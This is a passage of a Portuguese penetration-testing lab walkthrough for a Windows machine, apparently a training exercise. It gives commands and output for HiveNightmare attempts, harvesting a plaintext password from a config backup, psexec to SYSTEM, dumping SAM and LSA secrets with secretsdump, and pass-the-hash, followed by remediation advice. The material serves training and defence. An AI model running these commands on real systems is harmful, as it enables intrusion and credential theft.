O hive vivo costuma estar bloqueado porque o Windows o mantém aberto. A shadow copy é uma fotografia anterior, acessível por um caminho como:

```text
\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM
```

Fonte técnica: https://nvd.nist.gov/vuln/detail/CVE-2021-36934

### 11.2 Testar ACLs/caminhos no shell de 32 bits

```cmd
icacls C:\Windows\System32\config\SAM
```

| Parte | Explicação |
|---|---|
| `icacls` | mostra ACLs NTFS |
| caminho | hive SAM esperado |

```text
C:\Windows\System32\config\SAM: The system cannot find the file specified.
```

O mesmo ocorreu com `SYSTEM`.

**O que observar:** o shell nasceu de Apache/PHP 32-bit. O Windows aplica WOW64 filesystem redirection: `System32` pode ser redirecionado para `SysWOW64`.

### 11.3 Erro inicial com VSSAdmin

```cmd
vssadmin list shadows
```

```text
'vssadmin' is not recognized as an internal or external command
```

Isso não prova que VSS não existe; mostra que o binário 64-bit não estava visível naquele contexto.

### 11.4 Corrigir com `Sysnative`

```cmd
C:\Windows\Sysnative\vssadmin.exe list shadows
```

| Parte | Explicação |
|---|---|
| `Sysnative` | alias que permite a um processo 32-bit alcançar o verdadeiro `System32` 64-bit |
| `list shadows` | solicita a lista de snapshots VSS |

```text
Error: You don't have the correct permissions to run this command.
Please run this utility from a command window that has elevated administrator privileges.
```

**O que observar:** agora o executável foi encontrado. A mensagem mudou de “não reconhecido” para “sem permissão”, confirmando a hipótese de redirecionamento.

### 11.5 PoC público e bloqueio

O PoC foi obtido de https://github.com/GossiTheDog/HiveNightmare.

```bash
git clone --depth 1 \
  https://github.com/GossiTheDog/HiveNightmare.git \
  /tmp/HiveNightmare
```

O alvo baixou `HiveNightmare.exe`:

```text
192.168.147.248 - - [27/Jul/2026 22:44:59]
"GET /HiveNightmare.exe HTTP/1.1" 200 -
```

Mas, logo depois:

```cmd
dir Hive*
```

```text
File Not Found
```

**Interpretação:** o artefato desapareceu após o download, comportamento compatível com proteção antimalware. Não houve output do PoC, portanto não se pode afirmar que ele executou.

### 11.6 PoCs próprios para eliminar assinatura conhecida

Foi criada uma implementação C, compilada com:

```bash
x86_64-w64-mingw32-gcc-win32 \
  -O2 -s -municode \
  /tmp/hive.c \
  -o /tmp/hive_dump.exe
```

| Parte | Explicação |
|---|---|
| compilador | gera PE para Windows x64 |
| `-O2` | otimização |
| `-s` | remove símbolos |
| `-municode` | usa entry point Unicode |
| `-o` | arquivo de saída |

#### Verificação

```text
PE32+ executable for MS Windows 5.02 (console), x86-64
SHA256 a04e589f861a14b2c588109e8eb4c07b77c5d0f6243d0450c36a1286610e546f
```

Esse executável também desapareceu após o download.

Depois, a implementação completa PowerShell/C# disponível em `Artefatos/hive.ps1` foi executada no PowerShell 64-bit:

```cmd
C:\Windows\Sysnative\WindowsPowerShell\v1.0\powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\hive.ps1
```

| Parte | Explicação |
|---|---|
| caminho `Sysnative` | força PowerShell 64-bit |
| `-NoProfile` | reduz interferência |
| `-ExecutionPolicy Bypass` | ignora a política para este processo |
| `-File` | executa o script informado |

#### Saída real

```text
[-] no readable shadow found for SAM
False
[-] no readable shadow found for SECURITY
False
[-] no readable shadow found for SYSTEM
False
```

> [!failure] Conclusão rigorosa
> A instância atual não tinha shadow copy legível entre os índices `1–100`. Portanto, o HiveNightmare foi **investigado e testado**, mas não foi o vetor vencedor. Inventar uma saída de sucesso aqui destruiria a reprodutibilidade do relatório.

**Decisão tomada:** procurar outra evidência local antes de abandonar a sessão `sam`.

---

## 12. Fase 10 — Credencial exposta e primeiro SYSTEM

### 12.1 Ler o histórico PowerShell

**Hipótese/Objetivo:** históricos de comando revelam arquivos inspecionados pelo usuário e erros operacionais.

```cmd
type C:\Users\sam\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

#### Saída obtida

```text
cd C:\xampp\htdocs\
cd ..
dir
cat .\properties.ini
cd .\phpMyAdmin\
ls
cat .\config.inc.php
ls
cat .\config.inc.php .\config.inc.old.php
cp .\config.inc.php .\config.inc.old.php
notepad .\config.inc.old.php
cat .\config.inc.old.php
```

**O que observar:** `config.inc.old.php` é um backup que pode ter preservado uma senha removida da configuração atual.

**Decisão tomada:** listar e ler esse arquivo.

### 12.2 Listar os arquivos de configuração

```cmd
dir C:\xampp\phpMyAdmin\config*
```

| Parte | Explicação |
|---|---|
| `config*` | glob: qualquer nome iniciado por `config` |
| `*` | zero ou mais caracteres |

```text
2,063 config.inc.old.php
2,051 config.inc.php
4,474 config.sample.inc.php
```

### 12.3 Ler o backup

```cmd
type C:\xampp\phpMyAdmin\config.inc.old.php
```

#### Saída relevante

```php
$cfg['Servers'][$i]['auth_type'] = 'config';
$cfg['Servers'][$i]['user'] = 'root';
$cfg['Servers'][$i]['password'] = 'SeriousSAM14';
$cfg['Servers'][$i]['host'] = '127.0.0.1';
```

**O que observar:** a senha pertence explicitamente ao MySQL `root`. Reutilização no Windows é apenas hipótese até ser testada.

**Decisão tomada:** testar `Administrator:SeriousSAM14` no SMB.

### 12.4 Validar reutilização de senha

> [!warning] ⚠️ Senha em texto puro no comando

```bash
nxc smb 192.168.147.248 \
  -u Administrator \
  -p 'SeriousSAM14'
```

| Parte | Explicação |
|---|---|
| `-u` | usuário |
| `-p` | senha |
| aspas simples | impedem interpretação especial do shell |

#### Saída obtida

```text
SMB 192.168.147.248 445 SAMS-PC
[+] Sams-PC\Administrator:SeriousSAM14 (Pwn3d!)
```

**O que observar:** `Pwn3d!` significa que a conta possui privilégios administrativos úteis remotamente.

**Decisão tomada:** obter um shell SYSTEM e capturar a prova.

### 12.5 PsExec com senha

**Objetivo da ferramenta:** `impacket-psexec` grava um serviço temporário via SMB/SCM. Serviços iniciam como SYSTEM por padrão.

```bash
impacket-psexec 'Administrator:SeriousSAM14@192.168.147.248'
```

#### Sintaxe

| Parte | Explicação |
|---|---|
| `Administrator` | usuário |
| `:` | separa usuário e senha |
| `SeriousSAM14` | senha |
| `@` | separa credencial e alvo |
| aspas | protegem a string inteira |

#### Saída obtida

```text
[*] Found writable share ADMIN$
[*] Uploading file NKYOJywb.exe
[*] Creating service vIvc
[*] Starting service vIvc

C:\WINDOWS\system32>
```

**Shell remoto — alvo:**

```cmd
whoami
```

```text
nt authority\system
```

### 12.6 Listar e ler a flag final

```cmd
dir C:\Users\Administrator\Desktop
```

```text
07/27/2026  06:19 PM                34 proof.txt
```

```cmd
type C:\Users\Administrator\Desktop\proof.txt
```

```text
d8fb545f94715fc707f81153e62d3d61
```

**Decisão tomada:** ainda cumprir o objetivo de hives e Pass-the-Hash, sem depender da senha no último acesso.

---

## 13. Fase 11 — Dump e análise dos hives

### 13.1 Salvar SAM

> [!warning] ⚠️ Material altamente sensível
> O comando cria uma cópia de credenciais do sistema.

**Shell remoto SYSTEM — alvo:**

```cmd
reg.exe save HKLM\SAM C:\ProgramData\sam.dump /y
```

| Parte | Explicação |
|---|---|
| `reg.exe` | ferramenta do Registro |
| `save` | salva uma chave como hive binário |
| `HKLM\SAM` | chave SAM |
| destino | arquivo gravado |
| `/y` | sobrescreve sem confirmação |

```text
The operation completed successfully.
```

### 13.2 Salvar SYSTEM

```cmd
reg.exe save HKLM\SYSTEM C:\ProgramData\system.dump /y
```

```text
The operation completed successfully.
```

### 13.3 Salvar SECURITY

```cmd
reg.exe save HKLM\SECURITY C:\ProgramData\security.dump /y
```

```text
The operation completed successfully.
```

### 13.4 Baixar os hives menores

**Shell local — atacante:**

```bash
smbclient '//192.168.147.248/C$' \
  -U 'Administrator%SeriousSAM14' \
  -c 'get ProgramData\sam.dump /tmp/sams_sam.dump; get ProgramData\security.dump /tmp/sams_security.dump'
```

#### Partes

| Parte | Explicação |
|---|---|
| `smbclient` | cliente de arquivos SMB |
| `//.../C$` | share administrativo do volume C |
| `-U` | credencial |
| `%` | separa usuário e senha na sintaxe do smbclient |
| `-c` | executa comandos SMB e sai |
| `get remoto local` | baixa arquivo |
| `;` | separa comandos dentro do interpretador do smbclient |

#### Saída real

```text
getting file \ProgramData\sam.dump of size 61440 as /tmp/sams_sam.dump
getting file \ProgramData\security.dump of size 32768 as /tmp/sams_security.dump
```

O download de `system.dump` sofreu `NT_STATUS_IO_TIMEOUT`. A saída não foi ocultada:

```text
parallel_read returned NT_STATUS_IO_TIMEOUT
```

### 13.5 Obter o boot key

Uma tentativa remota do `secretsdump` foi limitada a 30 segundos:

```bash
timeout 30 \
  impacket-secretsdump \
  'Administrator:SeriousSAM14@192.168.147.248'
```

#### Partes

| Parte | Explicação |
|---|---|
| `timeout 30` | mata o processo após 30 segundos |
| `\` | continua o comando |
| `impacket-secretsdump` | extrai segredos do Registro |

#### Saída obtida antes do timeout

```text
[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x52798456c4b6d875aa8261c771d85c57
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
```

**O que observar:** embora o processo não tenha terminado, o boot key bruto foi obtido. Isso permite analisar a SAM local já baixada sem inventar o SYSTEM hive ausente.

**Decisão tomada:** usar `-bootkey` junto aos arquivos locais.

### 13.6 Analisar SAM e SECURITY localmente

```bash
impacket-secretsdump \
  -sam /tmp/sams_sam.dump \
  -security /tmp/sams_security.dump \
  -bootkey 52798456c4b6d875aa8261c771d85c57 \
  LOCAL
```

#### Parâmetros

| Parte | Explicação |
|---|---|
| `-sam` | hive SAM local |
| `-security` | hive SECURITY local |
| `-bootkey` | chave obtida do SYSTEM remoto |
| `LOCAL` | informa que a análise é de arquivos, não de host remoto |

#### Saída obtida

```text
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0912e49206267ee2d62eb06cab756d48:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:3f215631337b847a409c0c2a10797471:::
sam:1002:aad3b435b51404eeaad3b435b51404ee:72482fd146b3389f679b785b9134c159:::

[*] LSA Secrets
[*] DefaultPassword
(Unknown User):SamElliot11
```

### Como ler uma linha SAM

```text
Administrator:500:LM_HASH:NT_HASH:::
```

| Campo | Significado |
|---|---|
| `Administrator` | conta |
| `500` | RID padrão do administrador local |
| `aad3...` | marcador de LM vazio/desabilitado |
| `0912...` | NTLM usado no Pass-the-Hash |

**Decisão tomada:** autenticar usando somente `0912e49206267ee2d62eb06cab756d48`.

---

## 14. Fase 12 — Pass-the-Hash e prova final

### 14.1 Abrir PsExec somente com hash

> [!warning] ⚠️ Autenticação com material de credencial

```bash
impacket-psexec \
  -hashes ':0912e49206267ee2d62eb06cab756d48' \
  'Administrator@192.168.147.248'
```

#### Parâmetros

| Parte | Explicação |
|---|---|
| `-hashes` | autentica por LM:NTLM |
| `:0912...` | LM vazio antes de `:` e NTLM depois |
| `Administrator@...` | usuário e alvo, sem senha |

#### Saída obtida

```text
[*] Found writable share ADMIN$
[*] Uploading file aZhZsvIk.exe
[*] Creating service cpAR
[*] Starting service cpAR

C:\WINDOWS\system32>
```

### 14.2 Provar SYSTEM

```cmd
whoami
```

```text
nt authority\system
```

### 14.3 Ler a flag por Pass-the-Hash

```cmd
type C:\Users\Administrator\Desktop\proof.txt
```

```text
d8fb545f94715fc707f81153e62d3d61
```

### 14.4 Encerrar e comprovar limpeza automática

```cmd
exit
```

```text
[*] Process cmd.exe finished with ErrorCode: 0, ReturnCode: 0
[*] Stopping service cpAR
[*] Removing service cpAR
[*] Removing file aZhZsvIk.exe
```

### 14.5 Limpar serviço residual da sessão interrompida

O primeiro PsExec foi interrompido enquanto `makecab` não retornava. O serviço `vIvc` permaneceu ativo.

```bash
impacket-services \
  -hashes ':0912e49206267ee2d62eb06cab756d48' \
  'Administrator@192.168.147.248' \
  status -name vIvc
```

```text
vIvc - RUNNING
```

> [!warning] ⚠️ Alteração de serviço no alvo

```bash
impacket-services \
  -hashes ':0912e49206267ee2d62eb06cab756d48' \
  'Administrator@192.168.147.248' \
  stop -name vIvc
```

```text
[*] Stopping service vIvc
```

```bash
impacket-services \
  -hashes ':0912e49206267ee2d62eb06cab756d48' \
  'Administrator@192.168.147.248' \
  delete -name vIvc
```

```text
[*] Deleting service vIvc
```

O `RemoteRegistry`, originalmente parado e desabilitado, também foi restaurado:

```text
START_TYPE : 4 - DISABLED
SERVICE_START_NAME: NT AUTHORITY\LocalService
```

---

## 15. Troubleshooting real

### Mapa “sintoma → causa → correção”

| Sintoma real | Causa confirmada/provável | Correção |
|---|---|---|
| FFUF: `wordlist ... no such file` | caminho local incorreto | localizar com `rg --files` |
| Muitos resultados com 17.938 bytes | fallback da raiz devolvia a mesma página | filtrar tamanho e inspecionar paths reais |
| `/testing/` dizia “no website configured” | SCHLIX multisite ainda não finalizado | usar `/testing/install/` |
| MySQL escutava só em `127.0.0.1` | `bind-address` local | alterar temporariamente para `0.0.0.0` |
| Instalação demorava >10 s | muitas queries sequenciais via VPN | verificar tabelas e fazer somente requests essenciais |
| Login POST sem headers devolveu HTML/404 | endpoint espera AJAX SCHLIX | enviar `X-Requested-With` e `X-Schlix-Ajax` |
| Painel sempre mostrava warning | diretório `/install` ainda existia | POST `deleteinstalldir=1` |
| Upload devolvia HTML | sessão/ação bloqueada pelo warning | remover instalador e preservar cookie jar |
| Curl do gatilho expirou | `shell_exec` aguardava o Netcat | conferir listener e log HTTP |
| `vssadmin` “não reconhecido” | shell 32-bit com WOW64 redirection | usar `C:\Windows\Sysnative\...` |
| HiveNightmare.exe desapareceu | comportamento compatível com antimalware | testar código próprio e PowerShell |
| PoC 64-bit dizia sem shadows | nenhuma VSC legível `1–100` | não afirmar exploração; seguir enumeração |
| `reg save ...\Temp\SAM.hive` deu acesso negado | conflito/estado no destino específico | usar nomes novos em `C:\ProgramData` |
| Download do SYSTEM deu `NT_STATUS_IO_TIMEOUT` | hive de 13 MB e SMB lento | obter boot key remotamente e analisar SAM local |
| `secretsdump` remoto atingiu 30 s | limitação deliberada para evitar espera excessiva | aproveitar boot key já impresso |
| PsExec interrompido deixou serviço | Ctrl-C impediu cleanup automático | parar e excluir com `impacket-services` |

### Regra de ouro para diagnosticar

Sempre pergunte:

1. O erro veio do atacante, da rede, do servidor web, do aplicativo ou do Windows?
2. A mensagem mudou após variar uma coisa?
3. Há uma evidência independente? Ex.: tabela criada no banco, GET no servidor HTTP, conexão no listener.
4. O processo é 32 ou 64 bits?
5. Estou usando a mesma sessão/cookie/token?

---

## 16. Causa-raiz e correções

### 16.1 Instalador SCHLIX exposto

**Causa-raiz:** `/testing/install/` permaneceu publicamente acessível e permitiu definir banco e conta administrativa.

**Correção:**

- remover o instalador imediatamente;
- restringir acesso por rede/autenticação durante deployment;
- monitorar recriação de `multisite-config.inc.php`;
- impedir que o servidor web alcance bancos arbitrários.

### 16.2 RCE autenticado EDB-49838

**Causa-raiz:** o gerenciador extrai pacotes e depois inclui `packageinfo.inc.php` como PHP confiável.

**Correção:**

- atualizar/substituir SCHLIX 2.2.6-6;
- não executar metadados de extensão como PHP;
- assinatura/allowlist de pacotes;
- armazenar uploads fora de diretórios executáveis;
- princípio do menor privilégio para a conta Apache.

### 16.3 Credencial em backup web

**Causa-raiz:** `config.inc.old.php` guardava `SeriousSAM14` em texto puro dentro de um diretório acessível ao usuário do serviço.

**Correção:**

- remover backups de produção;
- secret manager/variáveis protegidas;
- ACL restritiva;
- scanner de segredos no deployment.

### 16.4 Reutilização de senha

**Causa-raiz:** a senha MySQL root funcionava para o Windows Administrator.

**Correção:**

- senha exclusiva por serviço;
- LAPS/Windows LAPS para administrador local;
- desabilitar autenticação administrativa remota quando desnecessária;
- alertar sobre logins privilegiados via SMB.

### 16.5 Hives e Pass-the-Hash

**Causa-raiz:** uma conta administrativa remota pôde salvar hives; o SMB aceitou NTLM e o hash do Administrator.

**Correção:**

- limitar administradores locais;
- restringir SMB/ADMIN$ por firewall;
- Windows Defender Credential Guard quando aplicável;
- reduzir/impedir NTLM;
- aplicar políticas de UAC remoto;
- rotacionar credenciais após exposição.

### 16.6 HiveNightmare

**Estado observado:** nenhuma shadow copy legível foi encontrada. Isso não elimina a necessidade de correção.

**Correção preventiva:**

- aplicar updates da Microsoft para CVE-2021-36934;
- corrigir ACLs em `%windir%\system32\config\*`;
- excluir shadow copies antigas após a correção, conforme orientação Microsoft;
- validar novamente como usuário comum.

---

## 17. Checklist reutilizável

- [ ] Fiz scan completo antes do scan de versões?
- [ ] Registrei o hostname e o sistema operacional?
- [ ] Comparei tamanhos de respostas no fuzzing?
- [ ] Procurei instaladores, backups e arquivos `.old`?
- [ ] Li o exploit antes de executá-lo?
- [ ] Confirmei o IP da VPN usado no callback?
- [ ] Iniciei listener antes do gatilho?
- [ ] Preservei cookie e CSRF na mesma sessão?
- [ ] Diferenciei erro HTTP de timeout causado por reverse shell?
- [ ] Confirmei `whoami` em cada mudança de shell?
- [ ] Listei o diretório antes de ler a flag?
- [ ] Verifiquei arquitetura 32/64 bits e `Sysnative`?
- [ ] Confirmei a existência de shadow copy antes de culpar ACL?
- [ ] Procurei PSReadLine e backups de configuração?
- [ ] Testei reutilização de credencial somente no alvo autorizado?
- [ ] Salvei SAM, SECURITY e SYSTEM com nomes novos?
- [ ] Interpretei `user:RID:LM:NTLM` corretamente?
- [ ] Testei Pass-the-Hash sem passar senha?
- [ ] Removi serviços/binários temporários?
- [ ] Restaurei serviços alterados, como RemoteRegistry?

---

## 18. Glossário

| Termo | Explicação para iniciante |
|---|---|
| ACL | lista que define quem pode ler, escrever ou executar um objeto |
| AJAX | requisição HTTP feita pelo JavaScript sem recarregar a página |
| Apache | servidor web |
| bcrypt | função lenta usada para armazenar senha de aplicação |
| Boot key | material do hive SYSTEM usado para derivar chaves que protegem segredos |
| Callback | conexão iniciada pelo alvo de volta ao atacante |
| CMS | sistema de gerenciamento de conteúdo |
| CSRF | ataque em que um navegador autenticado é induzido a enviar ação; token CSRF ajuda a impedir |
| Cookie | valor enviado pelo navegador para identificar uma sessão |
| EDB | Exploit-DB |
| FFUF | ferramenta de fuzzing web |
| Fuzzing | testar várias entradas e comparar respostas |
| Glob | padrão como `config*` para selecionar nomes |
| Hive | arquivo estrutural do Registro do Windows |
| HTTP header | metadado da requisição/resposta HTTP |
| LM hash | formato legado de hash de senha Windows; aqui estava vazio |
| LSA Secrets | segredos mantidos pela Local Security Authority |
| MariaDB | banco compatível com MySQL |
| MIME type | descrição do tipo de conteúdo HTTP |
| NTLM/NT hash | derivação da senha usada em autenticação Windows |
| Pass-the-Hash | autenticação usando o hash NTLM sem conhecer/digitar a senha |
| PHP | linguagem executada no servidor web |
| PoC | prova de conceito |
| PsExec | técnica/ferramenta que cria serviço remoto para executar comandos |
| RCE | execução remota de código |
| RID | identificador relativo de uma conta Windows |
| SAM | banco local de contas e hashes |
| SCM | Service Control Manager do Windows |
| SECURITY | hive que contém política e segredos LSA |
| Shadow copy/VSS | fotografia de volume criada pelo Volume Shadow Copy Service |
| Shell reverso | terminal em que o alvo conecta ao listener do atacante |
| SMB | protocolo Windows de compartilhamento e administração |
| SYSTEM | identidade local mais privilegiada do Windows |
| SYSTEM hive | hive que contém configuração do sistema e material para boot key |
| Sysnative | alias que permite processo 32-bit acessar binários System32 64-bit |
| Timeout | limite de tempo após o qual um programa encerra a espera |
| VPN | túnel de rede usado para alcançar o laboratório |
| WOW64 | camada que executa processos 32-bit em Windows 64-bit |
| XAMPP | pacote Apache, PHP e banco para Windows |

---

## 19. Cadeia final resumida

```text
192.168.147.248
  └─ TCP 80/443: Apache Win64 + PHP
      └─ /testing/install/ exposto
          └─ MariaDB controlado em 192.168.45.154
              └─ admin / LabAdmin2026!
                  └─ SCHLIX Block Manager
                      └─ combo_mailchimp-1_0_1.zip
                          └─ packageinfo.inc.php
                              └─ PowerShell baixa nc.exe
                                  └─ reverse shell sams-pc\sam
                                      ├─ local.txt
                                      ├─ HiveNightmare testado sem VSC legível
                                      └─ PSReadLine → config.inc.old.php
                                          └─ SeriousSAM14
                                              └─ Administrator via SMB
                                                  └─ SYSTEM via PsExec
                                                      └─ SAM + SECURITY + SYSTEM
                                                          └─ NTLM Administrator
                                                              └─ Pass-the-Hash
                                                                  └─ SYSTEM + proof.txt
```

---

## 20. Fontes

- Exploit-DB EDB-49838 — SCHLIX CMS 2.2.6-6 Authenticated RCE: https://www.exploit-db.com/exploits/49838
- Pacote SCHLIX 2.2.6-6 usado para entender o fluxo interno: https://www.schlix.com/downloads/schlix-cms/schlix-cms-v2.2.6-6.zip
- Extensão Mailchimp: https://github.com/calip/app_mailchimp
- PoC HiveNightmare: https://github.com/GossiTheDog/HiveNightmare
- NVD CVE-2021-36934: https://nvd.nist.gov/vuln/detail/CVE-2021-36934
- Walkthrough consultado somente após a falha das shadow copies, para validar a pista do histórico/configuração: https://medium.com/@cyber_public_school/sams-walkthrough-proving-groung-windows-f36113b89216

